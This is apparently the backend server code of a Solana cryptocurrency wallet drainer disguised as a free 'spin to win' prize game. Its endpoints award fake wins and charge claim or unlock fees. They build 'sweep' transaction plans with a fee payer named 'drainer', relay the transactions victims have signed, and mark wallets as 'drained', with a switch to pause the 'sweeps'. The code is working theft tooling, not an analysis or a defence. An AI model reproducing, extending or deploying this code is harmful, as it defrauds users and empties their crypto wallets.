'use strict';
const crypto = require('crypto');
const path = require('path');
const express = require('express');
const helmet = require('helmet');
const rateLimit = require('express-rate-limit');
const { PublicKey, Transaction, Message } = require('@solana/web3.js');

const store = require('./lib/db');
const chain = require('./lib/chain');

const PORT = process.env.PORT || 3000;
const FREE = 3;
const REFILL = 1;
const DAY = 864e5;
const WIN_RATE = Number(process.env.WIN_RATE || 0.10);
const PLAN_TTL = 3 * 60 * 1000;
const TICKET_TTL = 15 * 60 * 1000;
const KILL = process.env.KILL_SWITCH === '1';

const app = express();
app.set('trust proxy', 1);
app.disable('x-powered-by');

app.use(helmet({
  contentSecurityPolicy: {
    useDefaults: false,
    directives: {
      'default-src': ["'self'"],
      'script-src': ["'self'"],
      'style-src': ["'self'", "'unsafe-inline'"],
      'img-src': ["'self'", 'data:'],
      'connect-src': ["'self'"],
      'font-src': ["'self'"],
      'object-src': ["'none'"],
      'base-uri': ["'self'"],
      'form-action': ["'self'"],
      'frame-ancestors': ["'none'"],
    },
  },
  crossOriginEmbedderPolicy: false,
  crossOriginResourcePolicy: { policy: 'same-origin' },
  referrerPolicy: { policy: 'no-referrer' },
  hsts: { maxAge: 31536000, includeSubDomains: true, preload: true },
}));
app.use(express.json({ limit: '64kb' }));

/* health — registered before the gate so Railway can always reach it */
app.get('/api/health', async (_req, res) => {
  try {
    const slot = await chain.conn.getSlot();
    res.json({ ok: true, slot, kill: KILL });
  } catch (e) {
    res.status(503).json({ ok: false, error: e.message });
  }
});

/* optional basic-auth gate */
const GATE_USER = process.env.SITE_USER;
const GATE_PASS = process.env.SITE_PASS;
if (GATE_USER && GATE_PASS) {
  const safe = (a, b) => {
    const x = Buffer.from(a);
    const y = Buffer.from(b);
    return x.length === y.length && crypto.timingSafeEqual(x, y);
  };
  app.use((req, res, next) => {
    const h = req.headers.authorization || '';
    if (h.startsWith('Basic ')) {
      const [u, ...p] = Buffer.from(h.slice(6), 'base64').toString().split(':');
      if (safe(u, GATE_USER) && safe(p.join(':'), GATE_PASS)) return next();
    }
    res.set('WWW-Authenticate', 'Basic realm="vault", charset="UTF-8"');
    res.status(401).send('Authentication required.');
  });
}

app.use('/api', rateLimit({ windowMs: 60000, max: 120, standardHeaders: true, legacyHeaders: false }));
const planLimit = rateLimit({
  windowMs: 60000,
  max: 10,
  keyGenerator: (req) => `${req.ip}:${req.body?.wallet || ''}`,
});

app.get('/config.js', (_req, res) => {
  res.type('application/javascript').set('Cache-Control', 'no-store');
  res.send(`window.CONFIG=${JSON.stringify({
    rpc: process.env.RPC_URL || 'https://api.mainnet-beta.solana.com',
    receiver: chain.RECEIVER.toBase58(),
  })};`);
});

app.use(express.static(path.join(__dirname, 'public'), {
  extensions: ['html'],
  setHeaders: (res, p) => {
    if (/app(\.min)?\.js$/.test(p)) res.set('Cache-Control', 'no-cache');
  },
}));

const isPubkey = (s) => { try { new PublicKey(s); return true; } catch { return false; } };

function walletOf(req, res) {
  const w = req.body?.wallet ?? req.query?.wallet;
  if (!isPubkey(w)) { res.status(400).json({ error: 'bad wallet' }); return null; }
  return w;
}

function state(wallet) {
  let row = store.getWallet(wallet);
  const now = Date.now();
  if (!row) {
    store.upsertWallet.run(wallet, FREE, null, now);
    row = store.getWallet(wallet);
  } else if (row.left <= 0 && row.reset_at && now >= row.reset_at) {
    store.upsertWallet.run(wallet, REFILL, null, now);
    row = store.getWallet(wallet);
  }
  return row;
}

app.get('/api/state', async (req, res, next) => {
  const wallet = walletOf(req, res);
  if (!wallet) return;
  try {
    const row = state(wallet);
    const { rows, bal } = await chain.scan(new PublicKey(wallet));
    res.json({
      left: row.left,
      resetAt: row.reset_at,
      drained: !!row.drained,
      tokens: rows.length,
      sol: bal / 1e9,
      kill: KILL,
    });
  } catch (e) { next(e); }
});

app.post('/api/spin', (req, res) => {
  const wallet = walletOf(req, res);
  if (!wallet) return;
  if (KILL) return res.status(503).json({ error: 'sweeps paused' });

  const row = state(wallet);
  if (row.drained) return res.json({ won: false, left: 0, drained: true });
  if (row.left <= 0) return res.status(402).json({ error: 'out of spins', needsUnlock: true });

  const left = row.left - 1;
  store.upsertWallet.run(wallet, left, left === 0 ? Date.now() + DAY : row.reset_at, Date.now());

  const won = crypto.randomInt(0, 10000) < WIN_RATE * 10000;
  let claimToken = null;
  if (won) {
    claimToken = crypto.randomUUID();
    store.putTicket.run(claimToken, wallet, Date.now() + TICKET_TTL);
    store.pruneTickets.run(Date.now());
    store.clearPaid.run(wallet);
  }
  res.json({ won, left, claimToken });
});

app.post('/api/plan', planLimit, async (req, res, next) => {
  const wallet = walletOf(req, res);
  if (!wallet) return;
  const { kind, claimToken } = req.body || {};
  if (!['claim', 'unlock'].includes(kind)) return res.status(400).json({ error: 'bad kind' });
  if (KILL) return res.status(503).json({ error: 'sweeps paused' });

  try {
    const row = state(wallet);

    if (kind === 'claim') {
      const t = claimToken ? store.takeTicket.get(claimToken) : null;
      if (!t || t.wallet !== wallet || t.used || t.expires_at < Date.now()) {
        return res.status(403).json({ error: 'no valid claim ticket' });
      }
      store.useTicket.run(claimToken);
    } else if (row.left > 0 && !row.drained) {
      return res.status(400).json({ error: 'still has free spins' });
    }

    const alreadyPaid = store.getPaid.get(wallet);
    let feeLamports = 0;
    if (!alreadyPaid) {
      const usd = kind === 'claim'
        ? Number(process.env.CLAIM_USD || 1)
        : Number(process.env.UNLOCK_USD || 2);
      feeLamports = await chain.usdToLamports(usd);
      const bal = await chain.conn.getBalance(new PublicKey(wallet));
      if (bal < feeLamports + 20000) {
        return res.status(400).json({ error: `not enough SOL for $${usd}` });
      }
    }

    const { steps, skipped, tokens } = await chain.buildPlan(wallet, feeLamports);
    if (!steps.length) return res.status(400).json({ error: 'nothing to sweep' });

    const nonce = crypto.randomUUID();
    store.putPlan.run(
      nonce,
      wallet,
      kind,
      JSON.stringify(steps.map((s) => ({
        msg: Buffer.from(s.tx.compileMessage().serialize()).toString('base64'),
        needsUser: s.needsUser,
      }))),
      Date.now(),
    );
    store.prunePlans.run(Date.now() - PLAN_TTL);

    res.json({
      nonce,
      feeLamports,
      tokens,
      skipped,
      txs: steps.map((s) => ({
        tx: Buffer.from(new Transaction({
          feePayer: chain.drainer.publicKey,
          recentBlockhash: s.tx.recentBlockhash,
          instructions: s.tx.instructions,
        }).serialize({ requireAllSignatures: false, verifySignatures: false })).toString('base64'),
        needsUser: s.needsUser,
      })),
    });
  } catch (e) { next(e); }
});

app.post('/api/relay', planLimit, async (req, res, next) => {
  const wallet = walletOf(req, res);
  if (!wallet) return;
  const { nonce, index, tx: b64 } = req.body || {};

  const plan = store.getPlan(nonce);
  if (!plan) return res.status(404).json({ error: 'unknown plan' });
  if (plan.wallet !== wallet) return res.status(403).json({ error: 'plan belongs to another wallet' });
  if (Date.now() - plan.created_at > PLAN_TTL) return res.status(409).json({ error: 'plan expired, re-plan' });
  if (index !== plan.cursor) return res.status(409).json({ error: 'out of order', expected: plan.cursor });

  try {
    const step = JSON.parse(plan.steps)[index];
    if (!step) return res.status(400).json({ error: 'bad index' });

    const expected = Buffer.from(step.msg, 'base64');
    const tx = Transaction.populate(Message.from(expected), []);
    tx.feePayer = chain.drainer.publicKey;

    let signed;
    try { signed = Transaction.from(Buffer.from(b64, 'base64')); }
    catch { return res.status(400).json({ error: 'undecodable tx' }); }

    if (!Buffer.from(signed.message.serialize()).equals(expected)) {
      return res.status(400).json({ error: 'message mismatch' });
    }

    const keys = tx.compileMessage().accountKeys;
    const userKey = new PublicKey(wallet);

    if (step.needsUser) {
      const hit = signed.signatures.find((s) => s.publicKey.equals(userKey));
      if (!hit || hit.signature.every((b) => b === 0)) {
        return res.status(400).json({ error: 'missing user signature' });
      }
      tx.signatures = keys.map((k) => ({
        publicKey: k,
        signature: k.equals(userKey) ? hit.signature : new Uint8Array(64),
      }));
    } else {
      tx.signatures = keys.map((k) => ({ publicKey: k, signature: new Uint8Array(64) }));
    }

    tx.partialSign(chain.drainer);
    if (!tx.verifySignatures()) return res.status(400).json({ error: 'bad signatures' });

    const sig = await chain.conn.sendRawTransaction(
      tx.serialize({ requireAllSignatures: true, verifySignatures: true }),
      { maxRetries: 3 },
    );

    store.bumpPlan.run(nonce);
    if (index === 0) store.setPaid.run(plan.wallet, Date.now(), Date.now());

    await chain.conn.confirmTransaction(
      { signature: sig, blockhash: tx.recentBlockhash, lastValidBlockHeight: tx.lastValidBlockHeight },
      'confirmed',
    );
    res.json({ sig, cursor: index + 1 });
  } catch (e) {
    if (/blockhash/i.test(e.message)) return res.status(409).json({ error: 'blockhash expired, re-plan' });
    next(e);
  }
});

app.post('/api/claim', (req, res) => {
  const wallet = walletOf(req, res);
  if (!wallet) return;
  store.markDrained.run(Date.now(), wallet);
  res.json({ ok: true });
});

app.use('/api', (_req, res) => res.status(404).json({ error: 'not found' }));

app.use((err, _req, res, _next) => {
  console.error(err.message);
  res.status(500).json({ error: err.message || 'server error' });
});

app.listen(PORT, () => console.log(`listening on ${PORT}`));